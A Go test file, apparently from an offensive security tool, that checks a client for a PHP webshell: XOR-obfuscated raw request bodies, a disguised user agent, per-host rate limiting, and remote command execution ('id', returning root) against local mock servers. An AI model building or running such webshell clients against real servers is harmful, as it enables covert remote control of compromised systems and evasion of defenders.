package session

import (
	"context"
	"encoding/base64"
	"io"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"
)

const testXORKey = "7cc6f0827163d5f2"

func resetXORLimiter() {
	xorShellLimiter.mu.Lock()
	xorShellLimiter.last = map[string]time.Time{}
	xorShellLimiter.mu.Unlock()
}

func xorDecode(body string) (string, error) {
	raw, err := base64.StdEncoding.DecodeString(body)
	if err != nil {
		return "", err
	}
	k := []byte(testXORKey)
	out := make([]byte, len(raw))
	for i := range raw {
		out[i] = raw[i] ^ k[(i+1)&15]
	}
	return string(out), nil
}

func decodeXORBody(t *testing.T, body string) string {
	t.Helper()
	s, err := xorDecode(body)
	if err != nil {
		t.Fatalf("bad body: %v", err)
	}
	return s
}

// 协议第 2 步最容易写错：下标必须是 (i+1)&15，不是 i。
func TestCustomXORBodyUsesShiftedKey(t *testing.T) {
	plain := "junk| echo 1; "
	got := decodeXORBody(t, string(customXORBody(testXORKey, "<?php echo 1; ?>")))
	if got != plain {
		t.Fatalf("decoded = %q, want %q", got, plain)
	}
	// i=0 必须用 KEY[1]='c'，i=15 回到 KEY[0]='7'。
	raw, _ := base64.StdEncoding.DecodeString(string(customXORBody(testXORKey, "x")))
	if raw[0] != 'j'^testXORKey[1] {
		t.Fatalf("first byte uses wrong key index: got %#x", raw[0])
	}
}

func TestCustomXORRequestIsRawBody(t *testing.T) {
	defer resetXORLimiter()
	old := xorShellMinInterval
	xorShellMinInterval = time.Millisecond
	defer func() { xorShellMinInterval = old; resetXORLimiter() }()

	type captured struct{ method, host, ct, conn, ua, body string }
	var mu sync.Mutex
	var got captured

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		mu.Lock()
		got = captured{r.Method, r.Host, r.Header.Get("Content-Type"),
			r.Header.Get("Connection"), r.Header.Get("User-Agent"), string(b)}
		mu.Unlock()
		_, _ = w.Write([]byte("OK|apache|5.1.6"))
	}))
	defer srv.Close()

	sh, err := NewHTTPShell(srv.URL, testXORKey, LangPHPCustomXOR)
	if err != nil {
		t.Fatalf("new shell: %v", err)
	}
	php := `echo "OK|".get_current_user()."|".PHP_VERSION;`
	resp, err := sh.post(context.Background(), map[string][]string{testXORKey: {php}}, 0)
	if err != nil {
		t.Fatalf("post: %v", err)
	}
	if resp != "OK|apache|5.1.6" {
		t.Fatalf("response = %q", resp)
	}

	mu.Lock()
	defer mu.Unlock()
	if got.method != http.MethodPost {
		t.Errorf("method = %s", got.method)
	}
	if want := strings.TrimPrefix(srv.URL, "http://"); got.host != want {
		t.Errorf("Host = %q, want %q", got.host, want)
	}
	if got.ct != "application/octet-stream" {
		t.Errorf("Content-Type = %q", got.ct)
	}
	if !strings.EqualFold(got.conn, "close") {
		t.Errorf("Connection = %q, want close", got.conn)
	}
	if got.ua != "Mozilla/5.0" {
		t.Errorf("User-Agent = %q", got.ua)
	}
	// 裸 body：不能是 password=... 表单。
	if strings.Contains(got.body, "=") || strings.Contains(got.body, "&") {
		t.Errorf("body looks form-encoded: %q", got.body)
	}
	if decoded := decodeXORBody(t, got.body); decoded != "junk|"+php {
		t.Errorf("decoded body = %q", decoded)
	}
}

// 同一 host 的两次请求必须间隔 >= xorShellMinInterval（并发调用也要排队）。
func TestCustomXORRateLimit(t *testing.T) {
	resetXORLimiter()
	old := xorShellMinInterval
	xorShellMinInterval = 150 * time.Millisecond
	defer func() { xorShellMinInterval = old; resetXORLimiter() }()

	var mu sync.Mutex
	var arrivals []time.Time
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.ReadAll(r.Body)
		mu.Lock()
		arrivals = append(arrivals, time.Now())
		mu.Unlock()
		_, _ = w.Write([]byte("ok"))
	}))
	defer srv.Close()

	sh, err := NewHTTPShell(srv.URL, testXORKey, LangPHPCustomXOR)
	if err != nil {
		t.Fatal(err)
	}
	var wg sync.WaitGroup
	for i := 0; i < 3; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			_, _ = sh.post(context.Background(), map[string][]string{testXORKey: {"echo 1;"}}, 0)
		}()
	}
	wg.Wait()

	mu.Lock()
	defer mu.Unlock()
	if len(arrivals) != 3 {
		t.Fatalf("arrivals = %d", len(arrivals))
	}
	for i := 1; i < len(arrivals); i++ {
		if gap := arrivals[i].Sub(arrivals[i-1]); gap < 120*time.Millisecond {
			t.Fatalf("requests %d and %d only %v apart (limiter not enforced)", i-1, i, gap)
		}
	}
}

func TestCustomXORKeyLengthValidated(t *testing.T) {
	if _, err := NewHTTPShell("http://example.com/x.php", "short", LangPHPCustomXOR); err == nil {
		t.Fatal("short key must be rejected")
	}
	if _, err := NewHTTPShell("http://example.com/x.php", testXORKey, LangPHPCustomXOR); err != nil {
		t.Fatalf("16-byte key rejected: %v", err)
	}
}

func TestDecodeXORShellOutputLatin1Fallback(t *testing.T) {
	if got := decodeXORShellOutput([]byte{0x41, 0xC3, 0xA9}); got != "Aé" {
		t.Fatalf("utf-8 path: %q", got)
	}
	if got := decodeXORShellOutput([]byte{0x41, 0xFF}); got != "Aÿ" {
		t.Fatalf("latin-1 fallback: %q", got)
	}
}

// Exec 走完整链路：PHP 代码 → XOR 裸 body → eval 回显 → 哨兵提取。
func TestCustomXORExecEndToEnd(t *testing.T) {
	resetXORLimiter()
	old := xorShellMinInterval
	xorShellMinInterval = time.Millisecond
	defer func() { xorShellMinInterval = old; resetXORLimiter() }()

	sent := regexp.MustCompile(`echo "(?:\\n)?([0-9a-f]{8,12})"`)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		decoded, derr := xorDecode(string(b))
		if derr != nil {
			http.Error(w, "bad body", http.StatusBadRequest)
			return
		}
		php := strings.TrimPrefix(decoded, "junk|")
		ms := sent.FindAllStringSubmatch(php, -1)
		if len(ms) < 2 {
			http.Error(w, "payload lost sentinels", http.StatusInternalServerError)
			return
		}
		_, _ = w.Write([]byte(ms[0][1] + "uid=0(root)" + ms[len(ms)-1][1]))
	}))
	defer srv.Close()

	sh, err := NewHTTPShell(srv.URL, testXORKey, LangPHPCustomXOR)
	if err != nil {
		t.Fatal(err)
	}
	sh.SetFuncs([]string{"exec"}) // 生产路径由 probe 写入；单测直接注入
	out, _, err := sh.Exec(context.Background(), "id", 5*time.Second)
	if err != nil {
		t.Fatalf("exec: %v", err)
	}
	if out != "uid=0(root)" {
		t.Fatalf("exec output = %q", out)
	}
}
